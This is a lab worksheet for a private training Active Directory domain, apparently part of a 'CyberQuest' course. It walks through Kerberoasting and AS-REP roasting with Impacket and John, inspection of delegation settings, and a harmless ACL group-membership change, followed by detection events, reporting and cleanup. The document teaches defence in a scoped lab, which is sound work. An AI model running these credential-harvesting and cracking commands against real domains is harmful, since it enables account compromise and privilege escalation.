# CyberQuest Active Directory attack-path worksheet — Kerberos, delegation and ACLs

**Target:** only the private CyberQuest domain cq-lab.test, domain controller 192.168.77.30 and the synthetic objects created by Seed-ADSecurityScenarios.ps1. The worksheet is designed for the existing CQ-DC01/CQ-WIN01 environment. No customer, employer, school or public domain is in scope.

**Precondition:** take a clean Hypervisor snapshot of CQ-DC01 and CQ-WIN01 before seeding the scenarios. The seed script requires both an explicit lab confirmation switch and a snapshot confirmation switch. It refuses to run in a domain other than cq-lab.test.

## What is being seeded

The script creates a dedicated OU named LabScenarios and the following non-privileged test objects:

| Object | Deliberate setting | Learning purpose |
|---|---|---|
| svc.web | HTTP/cq-web.cq-lab.test SPN | Kerberoast service-ticket assessment |
| svc.legacy | Kerberos pre-authentication not required | AS-REP assessment |
| svc.frontend | SPN and constrained delegation to HTTP/cq-api.cq-lab.test | Constrained delegation properties |
| svc.backend | HTTP/cq-api.cq-lab.test SPN | Delegation destination |
| CQ-LAB-UNC01$ | Unconstrained delegation flag | Identify a risky computer-account flag |
| CQ-LAB-WEB01$ and CQ-LAB-API01$ | RBCD descriptor on API computer object | Inspect resource-based constrained delegation |
| CQ-LAB-CHANGEABLE | leo.morgan can write the member attribute | Prove a narrow ACL permission path |

The delegation computer objects are directory-only objects. They do not represent running services or a third member server. This lets you inspect the directory relationships safely; a full S4U ticket flow requires actual service hosts, SPNs and functioning services, which is a later multi-machine lab.

The group CQ-LAB-CHANGEABLE has no administrative privileges. Its only purpose is to demonstrate a low-privilege user changing membership of a harmless lab group.

## 1. Seed the directory scenarios

Copy Seed-ADSecurityScenarios.ps1 and Reset-ADSecurityScenarios.ps1 from the repository to a private folder on CQ-DC01. Open elevated PowerShell on that domain controller.

First verify the domain and base objects:

~~~powershell
Get-ADDomain | Select-Object DNSRoot,DistinguishedName,PDCEmulator
Get-ADOrganizationalUnit -LDAPFilter "(ou=CyberQuest)"
Get-ADUser -Identity "leo.morgan"
~~~

Expected observation: the DNS root is cq-lab.test, the CyberQuest OU exists and leo.morgan is present. If any of these checks fail, do not run the seed script; repair the base Windows AD lab first.

Run the script only after creating the VM snapshot:

~~~powershell
Set-Location C:\CyberQuest-Lab
.\Seed-ADSecurityScenarios.ps1 -ConfirmCyberQuestLab -SnapshotVerified
~~~

The script prompts for four different synthetic service-account passwords. Use lab-only values that satisfy the domain policy, never reuse a real password, and keep a private note of the two values you will test offline for svc.web and svc.legacy. The script does not write plaintext passwords into source files.

The seed guard verifies the domain name, checks that existing named accounts are already inside the LabScenarios OU, checks for SPN collisions and applies only the named training settings. The script must not be used as a general AD configuration tool.

### Verify the seeded objects

~~~powershell
Get-ADUser -Identity "svc.web" -Properties ServicePrincipalNames,Enabled |
  Select-Object SamAccountName,Enabled,ServicePrincipalNames
Get-ADUser -Identity "svc.legacy" -Properties DoesNotRequirePreAuth,Enabled |
  Select-Object SamAccountName,Enabled,DoesNotRequirePreAuth
Get-ADUser -Identity "svc.frontend" -Properties TrustedToAuthForDelegation,"msDS-AllowedToDelegateTo" |
  Select-Object SamAccountName,TrustedToAuthForDelegation,"msDS-AllowedToDelegateTo"
Get-ADComputer -Identity "CQ-LAB-UNC01" -Properties TrustedForDelegation |
  Select-Object Name,TrustedForDelegation
Get-ADComputer -Identity "CQ-LAB-API01" -Properties "msDS-AllowedToActOnBehalfOfOtherIdentity" |
  Select-Object Name,"msDS-AllowedToActOnBehalfOfOtherIdentity"
~~~

Do not infer success from the script's final message alone. Confirm the AD values. For the RBCD property, a populated security descriptor indicates that the resource computer has an explicit allowed-to-act-on-behalf-of descriptor. The ACL exercise below is separately verified from the group's security descriptor.

## 2. Prepare Kali and confirm only the lab DC

On Kali, create a private evidence folder and confirm the tools:

~~~bash
umask 077
mkdir -p evidence/cq-ad
command -v impacket-GetUserSPNs
command -v impacket-GetNPUsers
command -v john
~~~

Install the Kali tool package if necessary:

~~~bash
sudo apt update
sudo apt install impacket-scripts john
~~~

The Kali impacket-scripts package supplies the GetUserSPNs and GetNPUsers wrappers. Read the installed help rather than assuming options from an older Impacket release:

~~~bash
impacket-GetUserSPNs -h
impacket-GetNPUsers -h
~~~

Confirm name resolution and routing to the lab controller:

~~~bash
getent hosts CQ-DC01.cq-lab.test
ip route get 192.168.77.30
~~~

The returned address must be the private CyberQuest domain controller 192.168.77.30. If DNS or routing identifies another host, stop.

## 3. Kerberoasting assessment — one named SPN

A Kerberoast assessment requests a service ticket for a user account that has an SPN. The ticket can be validated offline against candidate passwords. The test does not require access to the service itself. It demonstrates why service accounts need long, unique, managed secrets and least privilege.

Request only the SPN assigned to svc.web:

~~~bash
impacket-GetUserSPNs \
  -dc-ip 192.168.77.30 \
  -request \
  -request-user svc.web \
  -outputfile evidence/cq-ad/svc-web-tgs.txt \
  cq-lab.test/leo.morgan
~~~

Impacket prompts for leo.morgan's lab password. Do not put it after the colon in the command, where it would be stored in shell history. The options mean:
- -dc-ip selects the specific domain controller;
- -request asks the KDC for the service ticket;
- -request-user restricts the request to the named SPN account;
- -outputfile stores the returned ticket material in a private lab file;
- the final value is the domain and authenticated lab user.

Expected observation: the tool identifies svc.web and its HTTP SPN, then writes the requested service-ticket hash in John/Hashcat format. If no SPN or ticket is returned, verify the AD SPN and domain DNS before changing any other setting.

### Offline audit with John

Check that your John build contains the Kerberos formats:

~~~bash
john --list=formats | grep -Ei 'krb5tgs|krb5asrep'
~~~

Enter the exact synthetic password you supplied for svc.web into a private wordlist prompt:

~~~bash
read -r -s -p 'Enter the synthetic svc.web test password: ' CQ_TEST
printf '\n'
printf '%s\n' "$CQ_TEST" > evidence/cq-ad/lab-candidates.txt
unset CQ_TEST
chmod 600 evidence/cq-ad/lab-candidates.txt
~~~

Then run the offline check:

~~~bash
john --format=krb5tgs \
  --wordlist=evidence/cq-ad/lab-candidates.txt \
  --pot=evidence/cq-ad/kerberoast.pot \
  evidence/cq-ad/svc-web-tgs.txt
john --show --format=krb5tgs \
  --pot=evidence/cq-ad/kerberoast.pot \
  evidence/cq-ad/svc-web-tgs.txt
~~~

The test is offline; John does not send password attempts to Active Directory. A match proves the synthetic password is present in your candidate list and matches the returned ticket. It does not prove that an unrelated account is compromised. No match proves only that this candidate list did not recover the hash.

## 4. AS-REP assessment — one named account

Kerberos pre-authentication normally requires the client to demonstrate knowledge of its secret before the KDC returns the AS response. The seeded svc.legacy account deliberately has the DONT_REQ_PREAUTH setting. Request only that known account:

~~~bash
impacket-GetNPUsers \
  -dc-ip 192.168.77.30 \
  -no-pass \
  -request \
  -format john \
  -outputfile evidence/cq-ad/svc-legacy-asrep.txt \
  cq-lab.test/svc.legacy
~~~

This request does not use a domain password. The options mean:
- -no-pass tells Impacket not to prompt for a password;
- -request asks the KDC for the AS response material;
- -format john writes the output in John the Ripper format;
- -outputfile stores the result in your private evidence directory.

Expected observation: the tool writes an AS-REP formatted record for svc.legacy. If it reports that pre-authentication is required, return to the domain controller and verify that the flag is enabled on the exact account. Do not broaden this test to a list of unknown users.

Enter the known synthetic lab password for svc.legacy into the same private candidate file using the protected read prompt, then audit offline:

~~~bash
read -r -s -p 'Enter the synthetic svc.legacy test password: ' CQ_TEST
printf '\n'
printf '%s\n' "$CQ_TEST" >> evidence/cq-ad/lab-candidates.txt
unset CQ_TEST
john --format=krb5asrep \
  --wordlist=evidence/cq-ad/lab-candidates.txt \
  --pot=evidence/cq-ad/asrep.pot \
  evidence/cq-ad/svc-legacy-asrep.txt
john --show --format=krb5asrep \
  --pot=evidence/cq-ad/asrep.pot \
  evidence/cq-ad/svc-legacy-asrep.txt
~~~

Do not use a real user's password or a public breached-password list. The point is to see how an account configured without pre-authentication exposes offline-verifiable material.

## 5. Delegation assessment — inspect all three designs

Return to elevated PowerShell on CQ-DC01. Read the constrained delegation settings:

~~~powershell
Get-ADUser -Identity "svc.frontend" -Properties TrustedToAuthForDelegation,"msDS-AllowedToDelegateTo" |
  Format-List SamAccountName,TrustedToAuthForDelegation,"msDS-AllowedToDelegateTo"
~~~

Confirm that svc.frontend is allowed to delegate only to HTTP/cq-api.cq-lab.test. Explain the effect of the protocol-transition flag and why the destination SPN must be correct.

Inspect the unconstrained computer setting:

~~~powershell
Get-ADComputer -Identity "CQ-LAB-UNC01" -Properties TrustedForDelegation |
  Format-List Name,TrustedForDelegation
~~~

Inspect the RBCD security descriptor on the resource computer:

~~~powershell
$api = Get-ADComputer -Identity "CQ-LAB-API01" -Properties "msDS-AllowedToActOnBehalfOfOtherIdentity"
$bytes = $api."msDS-AllowedToActOnBehalfOfOtherIdentity"
$sd = [System.Security.AccessControl.RawSecurityDescriptor]::new([byte[]]$bytes, 0)
$sd.DiscretionaryAcl | ForEach-Object {
    [pscustomobject]@{
        TrusteeSid = $_.SecurityIdentifier.Value
        AccessMask = $_.AccessMask
        AceType = $_.AceType
    }
} | Format-Table -AutoSize
~~~

The SID in the discretionary ACL should match CQ-LAB-WEB01. Explain the difference between unconstrained delegation, constrained delegation and RBCD. The seeded computer objects are directory-only; the full S4U ticket exchange is not claimed as implemented until actual Windows service hosts are joined and the services are configured.

## 6. ACL path — prove a harmless write permission

Inspect the changeable group's ACL:

~~~powershell
$group = Get-ADGroup -Identity "CQ-LAB-CHANGEABLE"
Get-Acl -Path ("AD:\" + $group.DistinguishedName) |
  Select-Object Owner,AccessToString |
  Format-List
~~~

The intended ACE grants leo.morgan WriteProperty on the member attribute of this group only. It does not grant access to Domain Admins or any privileged group.

Sign in to CQ-WIN01 as leo.morgan, open PowerShell and attempt the single controlled membership change:

~~~powershell
Add-ADGroupMember -Identity "CQ-LAB-CHANGEABLE" -Members "maya.chen"
Get-ADGroupMember -Identity "CQ-LAB-CHANGEABLE"
Remove-ADGroupMember -Identity "CQ-LAB-CHANGEABLE" -Members "maya.chen" -Confirm:$false
~~~

Expected observation: the add operation succeeds because the lab user has the scoped WriteProperty(member) ACE. The removal should also succeed for the same reason. If it fails, do not use Domain Admin to disguise the failure. Check the ACE, user's logon token, group replication and exact group DN.

This is a deliberate but harmless AD ACL mistake. In a real environment the same class of permission on a privileged group could become a privilege-escalation path. The CyberQuest practice group intentionally has no administrative role.

## 7. Detection and reporting

On CQ-DC01, inspect the Security log around the precise test time. Relevant events may include:
- 4769 — Kerberos service-ticket request (including the SPN/service name and encryption type);
- 4768 — Kerberos TGT request; inspect pre-authentication type for the AS-REP exercise;
- 5136 — directory object modification, when Directory Service Changes auditing and the required SACLs are configured;
- 4728 — member added to a global security-enabled group;
- 4729 — member removed from a global security-enabled group.

A ticket request by itself is normal domain activity. Correlate the requesting principal, SPN, encryption type, source host, frequency, account importance and expected service usage. Confirm which audit subcategories and SACLs were enabled before interpreting a missing event.

Your report must include the exact seeded account/object, command, date/time/timezone, observed event, hash format (never plaintext), demonstrated permission, impact boundary, benign alternative explanation, remediation, retest and remaining limitation.

## 8. Reset and cleanup

After preserving redacted notes, return to elevated PowerShell on CQ-DC01 and run:

~~~powershell
.\Reset-ADSecurityScenarios.ps1 -ConfirmCyberQuestLab -SnapshotVerified
~~~

The reset script verifies the exact cq-lab.test domain and refuses to operate without both switches. It removes the synthetic SPNs, restores pre-authentication, clears delegation/RBCD settings, removes the delegated group ACE and disables the lab service/computer objects. It leaves the dedicated OU and disabled objects for inspection.

Verify the reset:

~~~powershell
Get-ADUser -Identity "svc.legacy" -Properties DoesNotRequirePreAuth,Enabled
Get-ADUser -Identity "svc.web" -Properties ServicePrincipalNames,Enabled
Get-ADUser -Identity "svc.frontend" -Properties TrustedToAuthForDelegation,"msDS-AllowedToDelegateTo",Enabled
Get-ADComputer -Identity "CQ-LAB-UNC01" -Properties TrustedForDelegation,Enabled
Get-ADComputer -Identity "CQ-LAB-API01" -Properties "msDS-AllowedToActOnBehalfOfOtherIdentity",Enabled
~~~

The accounts should be disabled; SPNs and unsafe directory settings should be absent/false. Restore the VM snapshot if the lab does not return to the expected state.

On Kali, remove only the temporary hash/candidate files when the exercise is complete:

~~~bash
rm -f evidence/cq-ad/svc-web-tgs.txt
rm -f evidence/cq-ad/svc-legacy-asrep.txt
rm -f evidence/cq-ad/lab-candidates.txt
rm -f evidence/cq-ad/kerberoast.pot
rm -f evidence/cq-ad/asrep.pot
~~~

Ordinary file deletion is not guaranteed secure erasure on SSDs and modern filesystems. Never place a real user hash, password or credential dump in the lab evidence directory.

## References

- Kali Impacket package and current command options: https://www.kali.org/tools/impacket-scripts/
- Fortra/Impacket source: https://github.com/fortra/impacket
- Microsoft Active Directory security and delegation documentation: https://learn.microsoft.com/windows-server/identity/ad-ds/manage/component-updates/kerberos-authentication-overview
